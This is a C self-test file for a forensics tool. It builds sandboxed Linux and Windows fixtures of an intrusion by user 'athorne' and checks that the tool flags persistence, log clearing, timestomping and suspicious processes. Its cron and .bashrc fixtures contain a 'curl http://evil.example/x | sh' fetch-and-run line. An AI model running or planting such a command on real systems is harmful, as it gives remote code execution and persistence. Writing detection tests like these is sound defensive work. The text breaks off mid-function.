/* selftest_m4_forensics.c — v3 M4-B forensics 自检（设计文档 §3.12/§3.2.1）。
 * 暴露 void run_m4_forensics_selftests(void)（由 tests/selftest.c 的
 * run_selftests 接入）与 int m4_forensics_selftest_failures(void)。
 * 全部用 /tmp mkdtemp 沙箱 + CCS_AUDIT_ROOT 假根构造夹具；唯一真实
 * 系统接触是只读的 /proc 降级路径断言（沿用 M2 口径）。
 * 入口 fixture（M4 出口标准）：公开材料可推导的决赛深度 fixture 带
 * ground truth，覆盖：
 *   - 基础时间线（mtime 倒序、三要素齐全或显式 unknown）；
 *   - 跨 3 类证据的痕迹链（时间线 + 登录 + 持久化三类证据关联同一对象
 *     athorne：/home/athorne/.evil.sh、auth.log 登录痕迹、cron 持久化）；
 *   - 2 类反取证痕迹（日志清理标记 + 日志时间跳变缺口；批量异常时间戳
 *     与 timestomp mtime/ctime 矛盾为同类补充信号）；
 *   - positive/negative/not-applicable 对照（授权用户 alice 为 negative；
 *     系统更新峰与安装峰为排除对照；Windows 分支在 Linux 夹具上为
 *     not-applicable——forensics_windows_available()==0）。
 * Windows 适配用独立假根夹具（<root>/C/...）覆盖：users/find-media/
 * search/startup/procs/browser/logs/timeline --cluster。
 * 聚类纯函数用合成时间点单测锁定缺省参数（窗宽 3600 秒、最少文件数 5、
 * ctime 权重 1.0 / mtime 权重 0.5、下中位数阈值）。
 * 注意：utime 只能改 atime/mtime，ctime 恒为“现在”；聚类实现以 mtime
 * 分桶、ctime 同窗佐证（见 forensics_cluster_find 注释），夹具与生产
 * 均可用。夹具中未显式定时的文件用 scatter_rest_mtimes() 散布 mtime，
 * 避免“现在”时刻本身聚成假峰。
 */
#include <stdio.h>
#include "selftest.h" /* spath_register/spath_release/spath_free_all */
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>
#include <pwd.h>
#include <time.h>
#include <utime.h>
#include <dirent.h>

#include "../src/util.h"
#include "../src/config.h"
#include "../src/engine/engine.h"
#include "../src/core/forensics.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

int m4_forensics_selftest_failures(void) { return g_fail; }
int m4_forensics_selftest_skips(void) { return g_skip; }

static char g_sandbox[PATH_MAX];
static char g_old_root[PATH_MAX];
static int g_had_old_root = 0;
static int g_cfgseq = 0;

static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_m4_forensics: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}

static void wfile_bytes(const char *path, const unsigned char *data, size_t n)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_m4_forensics: cannot write %s\n", path); exit(1); }
    if (n) fwrite(data, 1, n, f);
    fclose(f);
}

static time_t mk_time(int year, int mon, int day, int hour, int min)
{
    struct tm tmv;
    memset(&tmv, 0, sizeof(tmv));
    tmv.tm_year = year - 1900;
    tmv.tm_mon = mon - 1;
    tmv.tm_mday = day;
    tmv.tm_hour = hour;
    tmv.tm_min = min;
    tmv.tm_isdst = -1;
    return mktime(&tmv);
}

static void set_mtime(const char *path, int year, int mon, int day, int hour, int min)
{
    time_t t = mk_time(year, mon, day, hour, min);
    struct utimbuf ub;
    ub.actime = t;
    ub.modtime = t;
    if (utime(path, &ub) != 0) {
        fprintf(stderr, "selftest_m4_forensics: utime failed %s\n", path);
        exit(1);
    }
}

static const char *my_username(void)
{
    static char buf[64];
    struct passwd *pw = getpwuid(getuid());
    if (pw && pw->pw_name) snprintf(buf, sizeof(buf), "%s", pw->pw_name);
    else snprintf(buf, sizeof(buf), "%u", (unsigned)getuid());
    return buf;
}

typedef int (*fr_fn)(const struct forensics_opts *, FILE *);

static char *capture(fr_fn fn, struct forensics_opts *o, int *rc_out)
{
    FILE *tmp = tmpfile();
    if (!tmp) { fprintf(stderr, "selftest_m4_forensics: tmpfile failed\n"); exit(1); }
    int rc = fn(o, tmp);
    if (rc_out) *rc_out = rc;
    rewind(tmp);
    struct sbuf sb;
    sb_init(&sb);
    char buf[4096];
    size_t r;
    while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
    fclose(tmp);
    return sb.buf;
}

static int contains(const char *hay, const char *needle)
{
    return hay && needle && strstr(hay, needle) != NULL;
}

static int count_occurrences(const char *hay, const char *needle)
{
    if (!hay || !needle || !*needle) return 0;
    int n = 0;
    const char *p = hay;
    while ((p = strstr(p, needle)) != NULL) { n++; p++; }
    return n;
}

static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "cfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) {
        fprintf(stderr, "selftest_m4_forensics: cfg_load failed\n");
        exit(1);
    }
    spath_release(p);
}

/* 把 mtime 落在 2026-12-01 之后的全部常规文件散布到 2026-10-01 起
 * 每 5 小时一个时刻（各占不同小时桶），避免“现在”时刻聚成假峰。 */
static int g_scatter_idx = 0;

static void scatter_rec(const char *dir)
{
    DIR *d = opendir(dir);
    if (!d) return;
    struct dirent *de;
    while ((de = readdir(d)) != NULL) {
        if (strcmp(de->d_name, ".") == 0 || strcmp(de->d_name, "..") == 0)
            continue;
        char *child = str_fmt("%s/%s", dir, de->d_name);
        struct stat st;
        if (lstat(child, &st) != 0) { free(child); continue; }
        if (S_ISDIR(st.st_mode) && !S_ISLNK(st.st_mode)) {
            scatter_rec(child);
        } else if (S_ISREG(st.st_mode)) {
            if (st.st_mtime > mk_time(2026, 12, 1, 0, 0)) {
                time_t t = mk_time(2026, 10, 1, 0, 0) +
                           (time_t)g_scatter_idx * 5 * 3600;
                g_scatter_idx++;
                struct utimbuf ub;
                ub.actime = t;
                ub.modtime = t;
                utime(child, &ub);
            }
        }
        free(child);
    }
    closedir(d);
}

/* ---- Linux 决赛深度 fixture（ground truth） ----
 * 安装时间：/etc/machine-id mtime 2026-01-01 00:00。
 * 埋点峰（候选）：6 个文件 mtime 2026-11-29 18:05–18:28（含 3 个共享
 * 18:15:00 的批量时间戳），对象 athorne。
 * 安装峰（排除）：5 个文件 mtime 2026-01-01 02:05–02:40。
 * 更新峰（排除）：6 个 /usr/lib 文件 mtime 2026-11-20 10:05–10:40，
 * /var/log/dpkg.log 在窗内有 3 行。
 * timestomp：/home/athorne/stomped.txt mtime 2020-06-01（ctime 为现在）。
 * 痕迹链对象 athorne：timeline（home 文件）+ users（未授权 + auth.log
 * 登录痕迹）+ startup（cron 持久化）三类证据关联。
 * negative 对照：alice（授权用户、正常媒体、正常登录）。 */
static void build_linux_fixture(void)
{
    cfg_reset();
    set_cfg("[profile.effective]\n"
            "checks.scenario_baseline.expected_values.expected_users = alice\n");

    char *p = spath("etc/passwd");
    wfile(p, "root:x:0:0:root:/root:/bin/bash\n"
             "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
             "athorne:x:1001:1001:Athorne:/home/athorne:/bin/bash\n");
    spath_release(p);
    p = spath("etc/group");
    wfile(p, "root:x:0:\nsudo:x:27:alice\n");
    spath_release(p);
    p = spath("etc/machine-id");
    wfile(p, "0123456789abcdef0123456789abcdef\n");
    set_mtime(p, 2026, 1, 1, 0, 0);
    spath_release(p);

    /* 埋点峰：6 文件 */
    static const struct { const char *rel; int h; int m; } planted[] = {
        { "home/athorne/.evil.sh", 18, 5 },
        { "home/athorne/evil.mp3", 18, 10 },
        { "home/athorne/note.txt", 18, 15 },
        { "tmp/backdoor.sh", 18, 15 },
        { "home/athorne/.hidden/file.txt", 18, 15 },
        { "home/athorne/planted6.txt", 18, 28 },
    };
    for (size_t i = 0; i < sizeof(planted) / sizeof(planted[0]); i++) {
        /* 与上一文件共享 mtime 秒时隔 1 秒建：ctime 须相差 >=1 秒，
         * “异常批量时间戳”注记（共享 mtime 但 ctime 不同）才触发。 */
        if (i > 0 && planted[i].h == planted[i - 1].h &&
            planted[i].m == planted[i - 1].m)
            sleep(1);
        p = spath(planted[i].rel);
        wfile(p, "planted\n");
        set_mtime(p, 2026, 11, 29, planted[i].h, planted[i].m);
        spath_release(p);
    }
    /* evil.mp3 写 PNG magic：find-media 应报 magic 与扩展名不符。 */
    static const unsigned char png_magic[12] = {
        0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n', 0, 0, 0, 0
    };
    p = spath("home/athorne/evil.mp3");
    wfile_bytes(p, png_magic, sizeof(png_magic));
    set_mtime(p, 2026, 11, 29, 18, 10);
    spath_release(p);
    /* timestomp 文件：mtime 远早于 ctime（现在）。 */
    p = spath("home/athorne/stomped.txt");
    wfile(p, "stomped\n");
    set_mtime(p, 2020, 6, 1, 12, 0);
    spath_release(p);

    /* 安装峰：5 文件 */
    static const char *install_files[] = {
        "etc/install-a.txt", "etc/install-b.txt", "usr/lib/libc1.so",
        "usr/lib/libc2.so", "usr/bin/inst-e"
    };
    static const int install_mins[] = { 5, 12, 20, 30, 40 };
    for (size_t i = 0; i < sizeof(install_files) / sizeof(install_files[0]); i++) {
        p = spath(install_files[i]);
        wfile(p, "install\n");
        set_mtime(p, 2026, 1, 1, 2, install_mins[i]);
        spath_release(p);
    }

    /* 更新峰：6 个 /usr/lib 文件 + dpkg.log 窗内 3 行 */
    for (int i = 0; i < 6; i++) {
        char rel[64];
        snprintf(rel, sizeof(rel), "usr/lib/upd%d.so", i);
        p = spath(rel);
        wfile(p, "update\n");
        set_mtime(p, 2026, 11, 20, 10, 5 + i * 6);
        spath_release(p);
    }
    p = spath("var/log/dpkg.log");
    wfile(p, "2026-11-20 10:10:00 install foo:amd64 1.0\n"
             "2026-11-20 10:15:00 install bar:amd64 2.0\n"
             "2026-11-20 10:20:00 install baz:amd64 3.0\n");
    spath_release(p);

    /* 散布正常文件 */
    static const struct { const char *rel; int mon; int day; } normal[] = {
        { "home/alice/note.txt", 11, 1 },
        { "home/alice/old.txt", 11, 15 },
        { "etc/motd", 11, 25 },
        { "tmp/normal.txt", 11, 28 },
    };
    for (size_t i = 0; i < sizeof(normal) / sizeof(normal[0]); i++) {
        p = spath(normal[i].rel);
        wfile(p, "normal\n");
        set_mtime(p, 2026, normal[i].mon, normal[i].day, 9, 0);
        spath_release(p);
    }
    /* alice 的正常媒体（ID3 magic，与扩展名一致）。 */
    static const unsigned char id3_magic[12] = {
        'I', 'D', '3', 0, 0, 0, 0, 0, 0, 0, 0, 0
    };
    p = spath("home/alice/song.mp3");
    wfile_bytes(p, id3_magic, sizeof(id3_magic));
    set_mtime(p, 2026, 11, 10, 9, 0);
    spath_release(p);

    /* auth.log：失败登录 + sudo + 用户创建 + 日志清理 + 时间跳变缺口 */
    p = spath("var/log/auth.log");
    wfile(p,
          "Nov 29 18:00:00 host sshd[123]: Failed password for athorne from 10.0.0.5 port 22 ssh2\n"
          "Nov 29 18:10:00 host sudo: athorne : TTY=pts/0 ; PWD=/home/athorne ; USER=root ; COMMAND=/bin/bash\n"
          "Nov 29 18:15:00 host useradd[456]: new user: name=athorne, UID=1001\n"
          "Nov 29 18:20:00 host auditd: audit log cleared\n"
          "Jan 15 09:00:00 host sshd[789]: Accepted password for alice from 10.0.0.2 port 22 ssh2\n");
    spath_release(p);

    /* 痕迹链第三环：cron 持久化（athorne 的后门行） */
    p = spath("etc/cron.d/athorne");
    wfile(p, "* * * * * athorne curl http://evil.example/x | sh\n");
    spath_release(p);
    p = spath("etc/crontab");
    wfile(p, "0 0 * * * root /usr/bin/apt-get update\n");
    spath_release(p);
    p = spath("home/athorne/.bashrc");
    wfile(p, "curl http://evil.example/x | sh\n");
    spath_release(p);

    /* search 夹具：口令行（须脱敏） */
    p = spath("home/alice/.bash_history");
    wfile(p, "ls\npassword=hunter2\n");
    spath_release(p);

    g_scatter_idx = 0;
    scatter_rec(g_sandbox);
}

/* ---- 聚类纯函数 ---- */

static void test_cluster_pure(void)
{
    struct forensics_cluster_window wins[5];
    /* 单峰：6 文件 mtime 同窗、ctime 同窗（生产形态）→ 1 窗，分 9.0。 */
    struct forensics_time_point pts[6];
    time_t base = mk_time(2026, 11, 29, 18, 0);
    for (int i = 0; i < 6; i++) {
        pts[i].mtime = base + i * 300;
        pts[i].ctime = base + i * 300;
    }
    int n = forensics_cluster_find(pts, 6, 3600, 5, wins, 5);
    CHECK(n == 1);
    CHECK(n == 1 && wins[0].n_files == 6 && wins[0].n_mtime == 6);
    CHECK(n == 1 && wins[0].score >= 8.9 && wins[0].score <= 9.1);

    /* mtime-only 峰（ctime 退化为同一时刻，不在窗内）：分 3.0，仍成峰。 */
    for (int i = 0; i < 6; i++) {
        pts[i].mtime = base + i * 300;
        pts[i].ctime = mk_time(2026, 12, 2, 3, 0);
    }
    n = forensics_cluster_find(pts, 6, 3600, 5, wins, 5);
    CHECK(n == 1);
    CHECK(n == 1 && wins[0].score >= 2.9 && wins[0].score <= 3.1);

    /* 散布文件不成峰。 */
    struct forensics_time_point pts2[8];
    for (int i = 0; i < 8; i++) {
        pts2[i].mtime = mk_time(2026, 11, i + 1, 9, 0);
        pts2[i].ctime = pts2[i].mtime;
    }
    n = forensics_cluster_find(pts2, 8, 3600, 5, wins, 5);
    CHECK(n == 0);

    /* 低于最少文件数不成峰。 */
    struct forensics_time_point pts3[4];
    for (int i = 0; i < 4; i++) {
        pts3[i].mtime = base + i * 300;
        pts3[i].ctime = base + i * 300;
    }
    n = forensics_cluster_find(pts3, 4, 3600, 5, wins, 5);
    CHECK(n == 0);

    /* 两个相当的峰 + 背景：下中位数规则下两者都成峰。 */
    struct forensics_time_point pts4[16];
    for (int i = 0; i < 6; i++) {
        pts4[i].mtime = base + i * 300;
        pts4[i].ctime = base + i * 300;
    }
    time_t base2 = mk_time(2026, 11, 20, 10, 0);
    for (int i = 0; i < 6; i++) {
        pts4[6 + i].mtime = base2 + i * 300;
        pts4[6 + i].ctime = base2 + i * 300;
    }
    for (int i = 0; i < 4; i++) {
        pts4[12 + i].mtime = mk_time(2026, 11, i + 1, 9, 0);
        pts4[12 + i].ctime = pts4[12 + i].mtime;
    }
    n = forensics_cluster_find(pts4, 16, 3600, 5, wins, 5);
    CHECK(n == 2);

    /* 空输入与非法参数不崩溃。 */
    n = forensics_cluster_find(NULL, 0, 3600, 5, wins, 5);
    CHECK(n == 0);
    n = forensics_cluster_find(pts, 6, 0, 0, wins, 5);
    CHECK(n == 1); /* 窗宽/最少文件数 <=0 时取缺省值 */
}

/* ---- Linux：安装时间与 Windows 判定 ---- */

static void test_install_time_linux(void)
{
    CHECK(forensics_windows_available() == 0);
    time_t inst = forensics_install_time();
    CHECK(inst == mk_time(2026, 1, 1, 0, 0));
    time_t t = forensics_parse_time("2026-11-29 18:22:10");
    CHECK(t != (time_t)-1);
    CHECK(forensics_parse_time("not-a-time") == (time_t)-1);
}

/* ---- Linux：基础时间线 ---- */

static void test_timeline_linux(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.path = "/home/athorne";
    int rc = 0;
    char *out = capture(forensics_run_timeline, &o, &rc);
    CHECK(rc >= 0);
    /* 三要素：时间 + 用户（假根下文件属主为测试运行用户）+ 路径。 */
    CHECK(contains(out, "2026-11-29"));
    CHECK(contains(out, my_username()));
    CHECK(contains(out, "/home/athorne/.evil.sh"));
    /* timestomp 注记：mtime 远早于 ctime。 */
    CHECK(contains(out, "TIMESTOMP?"));
    CHECK(contains(out, "stomped.txt"));
    free(out);
}

/* ---- Linux：聚类找埋点（含排除对照） ---- */

static void test_cluster_linux(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.cluster = 1;
    int rc = 0;
    char *out = capture(forensics_run_timeline_cluster, &o, &rc);
    /* 候选文件 6 个（埋点峰）；3 个峰值窗：1 候选 + 2 排除。 */
    CHECK(rc == 6);
    CHECK(contains(out, "CLUSTER-WINDOW: start=2026-11-29 18:00:00"));
    CHECK(contains(out, "status=candidate"));
    CHECK(count_occurrences(out, "status=candidate") == 1);
    CHECK(count_occurrences(out, "status=excluded") == 2);
    CHECK(contains(out, "安装峰"));
    CHECK(contains(out, "系统更新/批量安装峰"));
    CHECK(contains(out, "CLUSTER-FILE: time=2026-11-29 18:05"));
    CHECK(contains(out, "/home/athorne/.evil.sh"));
    CHECK(contains(out, "user="));
    CHECK(contains(out, "path="));
    /* 异常批量时间戳：3 文件共享 mtime 18:15:00。 */
    CHECK(contains(out, "异常批量时间戳"));
    /* audit-only：只输出清单。 */
    CHECK(contains(out, "audit-only"));
    /* 机器可解析行齐全（供 Guesser pattern 7 消费）。 */
    CHECK(contains(out, "CLUSTER-WINDOW:"));
    CHECK(contains(out, "CLUSTER-FILE:"));
    free(out);

    /* forensics_cmd 分发：timeline --cluster。 */
    FILE *tmp = tmpfile();
    char *argv[] = { "timeline", "--cluster", NULL };
    int crc = forensics_cmd(2, argv, tmp);
    rewind(tmp);
    char buf[8192] = "";
    size_t r = fread(buf, 1, sizeof(buf) - 1, tmp);
    buf[r] = '\0';
    fclose(tmp);
    CHECK(crc == 0);
    CHECK(contains(buf, "status=candidate"));
}

/* ---- Linux：users（痕迹链第二环 + 反取证） ---- */

static void test_users_linux(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_users, &o, &rc);
    CHECK(rc >= 0);
    /* 攻击者用户 athorne：不在授权集内（CANDIDATE）；alice 不标。 */
    CHECK(contains(out, "athorne"));
    CHECK(contains(out, "不在 scenario 授权用户单内"));
    CHECK(!contains(out, "alice <-- CANDIDATE"));
    /* auth.log 摘要：失败登录 1、sudo 1、用户增删改 1。 */
    CHECK(contains(out, "失败登录=1"));
    CHECK(contains(out, "sudo=1"));
    CHECK(contains(out, "用户增删改=1"));
    /* 反取证：日志清理标记 + 时间跳变缺口。 */
    CHECK(contains(out, "ANTI-FORENSICS"));
    CHECK(contains(out, "日志清理"));
    CHECK(contains(out, "时间跳变缺口"));
    free(out);
}

/* ---- Linux：logs ---- */

static void test_logs_linux(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_logs, &o, &rc);
    CHECK(rc > 0);
    CHECK(contains(out, "事件总数="));
    CHECK(contains(out, "ANTI-FORENSICS"));
    CHECK(contains(out, "日志清理"));
    CHECK(contains(out, "时间跳变缺口"));
    free(out);
}

/* ---- Linux：find-media / search / startup（痕迹链第三环） ---- */

static void test_find_media_search_startup_linux(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.path = "/home";
    int rc = 0;
    char *out = capture(forensics_run_find_media, &o, &rc);
    CHECK(rc >= 2);
    CHECK(contains(out, "evil.mp3"));
    CHECK(contains(out, "SUSPECT: magic"));
    CHECK(contains(out, "hidden"));
    /* negative 对照：alice 的 song.mp3 与扩展名一致，不报 MISMATCH。 */
    CHECK(contains(out, "song.mp3"));
    CHECK(count_occurrences(out, "SUSPECT: magic") == 1);
    free(out);

    memset(&o, 0, sizeof(o));
    o.keyword = "password";
    o.path = "/home/alice";
    out = capture(forensics_run_search, &o, &rc);
    CHECK(rc >= 1);
    CHECK(contains(out, "***"));       /* 口令值已脱敏 */
    CHECK(!contains(out, "hunter2")); /* 明文不得出现 */
    free(out);

    memset(&o, 0, sizeof(o));
    out = capture(forensics_run_startup, &o, &rc);
    CHECK(rc >= 1);
    CHECK(contains(out, "athorne"));
    CHECK(contains(out, "curl"));
    CHECK(contains(out, "SUSPECT"));
    free(out);
}

/* ---- Windows 夹具 ----
 * 假根 <root>/C/...：本地账户 athorne（未授权）、Run 键 + 计划任务 +
 * 服务持久化、tasklist/netstat 后门进程、Security 事件（失败登录/
 * 用户创建/日志清理/记录号缺口）、Chrome 下载可疑文件、埋点峰与更新峰。 */
static void build_win_fixture(void)
{
    cfg_reset();
    set_cfg("[profile.effective]\n"
            "checks.scenario_baseline.expected_values.expected_users = alice\n");

    char *p = spath("C/Users/alice/NTUSER.DAT");
    wfile(p, "x");
    set_mtime(p, 2026, 11, 1, 9, 0);
    spath_release(p);
    p = spath("C/Users/athorne/NTUSER.DAT");
    wfile(p, "x");
    set_mtime(p, 2026, 11, 29, 18, 22);
    spath_release(p);
    p = spath("C/Users/Public/keep.txt");
    wfile(p, "public\n");
    spath_release(p);

    p = spath("C/Windows/admins.txt");
    wfile(p, "alice\nAdministrator\n");
    spath_release(p);
    p = spath("C/Windows/runkeys.txt");
    wfile(p, "    EvilRun    REG_SZ    C:\\Users\\athorne\\evil.exe\n"
             "    OneDrive    REG_SZ    C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\n");
    spath_release(p);
    p = spath("C/Windows/schtasks.txt");
    wfile(p, "TaskName:  \\EvilTask\n"
             "Task To Run:  C:\\Users\\athorne\\evil.exe\n"
             "\n"
             "TaskName:  \\Microsoft\\Windows\\UpdateOrchestrator\\Reboot\n"
             "Task To Run:  C:\\Windows\\System32\\MusNotification.exe\n");
    spath_release(p);
    p = spath("C/Windows/services.txt");
    wfile(p, "EvilSvc|Running|Auto|C:\\Users\\athorne\\evil.exe\n"
             "Spooler|Running|Auto|C:\\Windows\\System32\\spoolsv.exe\n");
    spath_release(p);
    p = spath("C/Windows/tasklist.csv");
    wfile(p, "\"Image Name\",\"PID\",\"Session Name\",\"Session#\",\"Mem Usage\",\"Status\",\"User Name\",\"CPU Time\",\"Window Title\",\"ExecutablePath\"\n"
             "\"evil.exe\",\"1234\",\"Console\",\"1\",\"5,000 K\",\"Running\",\"ATHORNE-PC\\athorne\",\"0:00:01\",\"N/A\",\"C:\\Users\\athorne\\evil.exe\"\n"
             "\"explorer.exe\",\"2345\",\"Console\",\"1\",\"50,000 K\",\"Running\",\"ATHORNE-PC\\alice\",\"0:05:00\",\"N/A\",\"C:\\Windows\\explorer.exe\"\n");
    spath_release(p);
    p = spath("C/Windows/netstat.txt");
    wfile(p, "  TCP    0.0.0.0:4444           0.0.0.0:0              LISTENING       1234\n"
             "  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       4\n");
    spath_release(p);
    p = spath("C/Windows/System32/winevt/Logs/Security.txt");
    wfile(p, "2026-11-29 18:22:10 RecordID=100 EventID=4625 user=athorne src=10.0.0.5 logon failed\n"
             "2026-11-29 18:23:10 RecordID=101 EventID=4625 user=athorne src=10.0.0.5 logon failed\n"
             "2026-11-29 18:24:10 RecordID=105 EventID=4624 user=athorne logon success\n"
             "2026-11-29 18:25:10 RecordID=106 EventID=4720 user=athorne account created\n"
             "2026-11-29 18:26:10 RecordID=107 EventID=1102 audit log cleared\n");
    spath_release(p);
    p = spath("C/Windows/System32/winevt/Logs/System.txt");
    wfile(p, "2026-11-29 18:27:10 RecordID=200 EventID=7045 service EvilSvc installed\n");
    spath_release(p);
    char epoch[32];
    snprintf(epoch, sizeof(epoch), "%lld\n", (long long)mk_time(2026, 1, 1, 0, 0));
    p = spath("C/Windows/install-date.txt");
    wfile(p, epoch);
    spath_release(p);
    p = spath("C/Windows/update-history.txt");
    wfile(p, "2026-11-20 10:10:00\n2026-11-20 10:15:00\n2026-11-20 10:20:00\n");
    spath_release(p);

    /* Windows 埋点峰：6 文件 mtime 2026-11-29 18:05–18:28。 */
    for (int i = 0; i < 6; i++) {
        char rel[96];
        snprintf(rel, sizeof(rel), "C/Users/athorne/planted%d.txt", i);
        p = spath(rel);
        wfile(p, "planted\n");
        set_mtime(p, 2026, 11, 29, 18, 5 + i * 4);
        spath_release(p);
    }
    /* Windows 更新峰：6 个 C:/Windows 文件 + 更新历史 3 行。 */
    for (int i = 0; i < 6; i++) {
        char rel[96];
        snprintf(rel, sizeof(rel), "C/Windows/System32/upd%d.dll", i);
        p = spath(rel);
        wfile(p, "update\n");
        set_mtime(p, 2026, 11, 20, 10, 5 + i * 6);
        spath_release(p);
    }
    /* Windows 媒体伪装 + Startup 文件夹 + 浏览器下载 + 搜索夹具。 */
    static const unsigned char png_magic[12] = {
        0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n', 0, 0, 0, 0
    };
    p = spath("C/Users/athorne/evil.mp3");
    wfile_bytes(p, png_magic, sizeof(png_magic));
    set_mtime(p, 2026, 11, 29, 18, 10);
    spath_release(p);
    p = spath("C/Users/athorne/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/evil.lnk");
    wfile(p, "lnk\n");
    set_mtime(p, 2026, 11, 29, 18, 12);
    spath_release(p);
    p = spath("C/Users/athorne/AppData/Local/Google/Chrome/User Data/Default/History");
    /* 注意：wfile 用 fputs，内容不得含 \0（会被截断，URL 写不进去）。 */
    wfile(p, "SQLite format 3 garbage https://evil.example/download/malware.exe end\n");
    spath_release(p);
    p = spath("C/Users/athorne/notes.txt");
    wfile(p, "evil plan here\n");
    spath_release(p);

    g_scatter_idx = 0;
    scatter_rec(g_sandbox);
}

static void test_windows_available(void)
{
    CHECK(forensics_windows_available() == 1);
    time_t inst = forensics_install_time();
    CHECK(inst == mk_time(2026, 1, 1, 0, 0));
}

static void test_users_win(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_users, &o, &rc);
    CHECK(rc >= 0);
    CHECK(contains(out, "Windows"));
    CHECK(contains(out, "athorne"));
    CHECK(contains(out, "不在 scenario 授权用户单内"));
    CHECK(contains(out, "alice"));
    CHECK(!contains(out, "Public <-- CANDIDATE"));
    CHECK(contains(out, "失败登录=2"));
    CHECK(contains(out, "用户创建=1"));
    CHECK(contains(out, "日志清理=1"));
    CHECK(contains(out, "ANTI-FORENSICS"));
    CHECK(contains(out, "记录号缺口"));
    free(out);
}

static void test_logs_win(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_logs, &o, &rc);
    CHECK(rc > 0);
    CHECK(contains(out, "失败登录=2"));
    CHECK(contains(out, "服务安装=1"));
    CHECK(contains(out, "ANTI-FORENSICS"));
    CHECK(contains(out, "日志清理"));
    CHECK(contains(out, "记录号缺口"));
    free(out);
}

static void test_startup_win(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_startup, &o, &rc);
    CHECK(rc >= 4);
    CHECK(contains(out, "EvilRun"));
    CHECK(contains(out, "EvilTask"));
    CHECK(contains(out, "EvilSvc"));
    CHECK(contains(out, "evil.lnk"));
    CHECK(contains(out, "SUSPECT"));
    CHECK(contains(out, "Run 键"));
    CHECK(contains(out, "计划任务"));
    free(out);
}

static void test_procs_win(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_procs, &o, &rc);
    CHECK(rc == 2);
    CHECK(contains(out, "evil.exe"));
    CHECK(contains(out, "1234"));
    CHECK(contains(out, "athorne"));
    CHECK(contains(out, "4444"));
    CHECK(contains(out, "SUSPECT"));
    CHECK(contains(out, "explorer.exe"));
    free(out);
}

static void test_browser_win(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    int rc = 0;
    char *out = capture(forensics_run_browser, &o, &rc);
    CHECK(rc >= 1);
    CHECK(contains(out, "evil.example"));
    CHECK(contains(out, "malware.exe"));
    free(out);
}

static void test_find_media_search_win(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.path = "C:/Users/athorne";
    int rc = 0;
    char *out = capture(forensics_run_find_media, &o, &rc);
    CHECK(rc >= 1);
    CHECK(contains(out, "evil.mp3"));
    CHECK(contains(out, "SUSPECT: magic"));
    CHECK(contains(out, "athorne"));
    free(out);

    memset(&o, 0, sizeof(o));
    o.keyword = "evil";
    o.path = "C:/Users/athorne";
    out = capture(forensics_run_search, &o, &rc);
    CHECK(rc >= 1);
    CHECK(contains(out, "notes.txt"));
    free(out);
}

static void test_timeline_cluster_win(void)
{
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));
    o.path = "C:/Users";
    int rc = 0;
    char *out = capture(forensics_run_timeline, &o, &rc);
    CHECK(rc >= 0);
    CHECK(contains(out, "2026-11-29"));
    CHECK(contains(out, "athorne"));
    CHECK(contains(out, "planted0.txt"));
    free(out);

    memset(&o, 0, sizeof(o));
    o.cluster = 1;
    o.path = "C:/Users";
    out = capture(forensics_run_timeline_cluster, &o, &rc);
    CHECK(rc >= 6);
    CHECK(contains(out, "CLUSTER-WINDOW: start=2026-11-29 18:00:00"));
    CHECK(contains(out, "status=candidate"));
    CHECK(contains(out, "user=athorne"));
    free(out);

    /* Windows 更新峰排除（全盘 C: 范围内含更新峰与埋点峰）。 */
    memset(&o, 0, sizeof(o));
    o.cluster = 1;
    o.path = "C:/Windows";
    out = capture(forensics_run_timeline_cluster, &o, &rc);
    CHECK(contains(out, "status=excluded"));
    CHECK(contains(out, "系统更新/批量安装峰"));
    free(out);
}

void run_m4_forensics_selftests(void)
{
    char tmpl[] = "/tmp/m4-forensics-XXXXXX";
    if (!mkdtemp(tmpl)) {
        fprintf(stderr, "selftest_m4_forensics: mkdtemp failed\n");
        g_fail++;
        return;
    }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    const char *old = getenv("CCS_AUDIT_ROOT");
    if (old) {
